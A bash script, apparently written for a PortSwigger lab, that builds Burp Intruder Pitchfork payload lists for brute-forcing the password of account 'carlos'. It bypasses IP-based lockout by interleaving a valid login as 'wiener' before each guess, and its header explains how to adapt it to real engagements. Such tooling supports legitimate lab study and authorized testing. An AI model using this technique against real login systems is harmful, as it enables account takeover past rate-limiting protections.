#!/usr/bin/env bash

set -euo pipefail

# -----------------------------------------------------------------------------
# Payload generator for an AUTHORIZED PortSwigger lab / approved assessment.
# This script only creates payload files. It does NOT send HTTP requests.
#
# REAL-ENGAGEMENT ADAPTATION POINTS:
# 1. Change WORKING_USERNAME and WORKING_PASSWORD to a controlled, valid test
#    account supplied for the assessment. Do not use an account without approval.
# 2. Change TARGET_USERNAME to the in-scope account whose password is being
#    tested, and only when this activity is explicitly authorized.
# 3. The current pattern puts one successful working-account login before every
#    target-account guess. Keep this pattern ONLY after confirming that a
#    successful login resets the same IP-based failed-login counter.
# 4. If the target application's reset behavior or request flow differs, adapt
#    the sequence and Intruder request manually. This script does not discover
#    the logic or verify that a login succeeded.
# 5. Keep the candidate list small and approved; stop if testing causes account
#    lockouts, service impact, or any behavior outside the agreed scope.
# -----------------------------------------------------------------------------

if [[ $# -ne 1 ]]; then
    echo "Usage: $0 <candidate_password_file>"
    exit 1
fi

# Resolve the directory containing this script. All output files are written
# beside this script, regardless of the directory from which it is launched.
SCRIPT_DIR="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"
CANDIDATE_FILE="$1"

# If a relative input path is not readable from the current working directory,
# also try resolving it relative to the script directory.
if [[ ! -r "$CANDIDATE_FILE" && "$CANDIDATE_FILE" != /* ]]; then
    CANDIDATE_FILE="$SCRIPT_DIR/$CANDIDATE_FILE"
fi

if [[ ! -f "$CANDIDATE_FILE" || ! -r "$CANDIDATE_FILE" ]]; then
    echo "Error: candidate password file not found or unreadable: $CANDIDATE_FILE" >&2
    exit 1
fi

# LAB VALUES — change these three values for an approved engagement as noted
# in the header comments above.
WORKING_USERNAME='wiener'
WORKING_PASSWORD='peter'
TARGET_USERNAME='carlos'

# Output files (created in the same directory as this script).
USER_FILE="$SCRIPT_DIR/usernames.txt"
PASS_FILE="$SCRIPT_DIR/passwords.txt"
PREVIEW_FILE="$SCRIPT_DIR/combined_preview.txt"

# Build into a temporary directory first so an input/processing error does not
# leave partially generated payload files.
TMP_DIR="$(mktemp -d "$SCRIPT_DIR/.payloads.XXXXXX")"
trap 'rm -rf -- "$TMP_DIR"' EXIT

TMP_USER_FILE="$TMP_DIR/usernames.txt"
TMP_PASS_FILE="$TMP_DIR/passwords.txt"
TMP_PREVIEW_FILE="$TMP_DIR/combined_preview.txt"

: > "$TMP_USER_FILE"
: > "$TMP_PASS_FILE"

candidate_count=0

while IFS= read -r candidate_password || [[ -n "$candidate_password" ]]; do
    # Strip a trailing carriage return when the input file uses CRLF endings.
    candidate_password="${candidate_password%$'\r'}"

    # Ignore blank lines.
    [[ -z "$candidate_password" ]] && continue

    # Sequence for each candidate:
    #   1) working account + known-valid password
    #   2) target account + one candidate password
    # This is the alternating sequence used by this lab. It assumes the
    # successful working-account login resets the relevant failure counter.
    printf '%s\n' "$WORKING_USERNAME" >> "$TMP_USER_FILE"
    printf '%s\n' "$WORKING_PASSWORD" >> "$TMP_PASS_FILE"

    printf '%s\n' "$TARGET_USERNAME" >> "$TMP_USER_FILE"
    printf '%s\n' "$candidate_password" >> "$TMP_PASS_FILE"

    candidate_count=$((candidate_count + 1))
done < "$CANDIDATE_FILE"

if (( candidate_count == 0 )); then
    echo "Error: candidate password file contains no non-empty entries." >&2
    exit 1
fi

# Preview is for checking alignment only; use the two separate files in
# Burp Intruder's Pitchfork payload sets.
paste -d ':' "$TMP_USER_FILE" "$TMP_PASS_FILE" > "$TMP_PREVIEW_FILE"

# Move completed files into place. Existing generated files with these names
# are replaced.
mv -- "$TMP_USER_FILE" "$USER_FILE"
mv -- "$TMP_PASS_FILE" "$PASS_FILE"
mv -- "$TMP_PREVIEW_FILE" "$PREVIEW_FILE"

total_requests=$((candidate_count * 2))

echo
echo "[+] Payload generation completed."
echo "[+] Candidate passwords: $candidate_count"
echo "[+] Total payload rows / requests: $total_requests"
echo
echo "[+] Generated beside this script:"
echo "    $USER_FILE"
echo "    $PASS_FILE"
echo "    $PREVIEW_FILE"
echo
echo "[!] Review combined_preview.txt before using the payloads."
echo "[!] In Burp Intruder, use Pitchfork and set concurrency to 1."
echo "[!] This script generates payloads only; it does not verify or send logins."
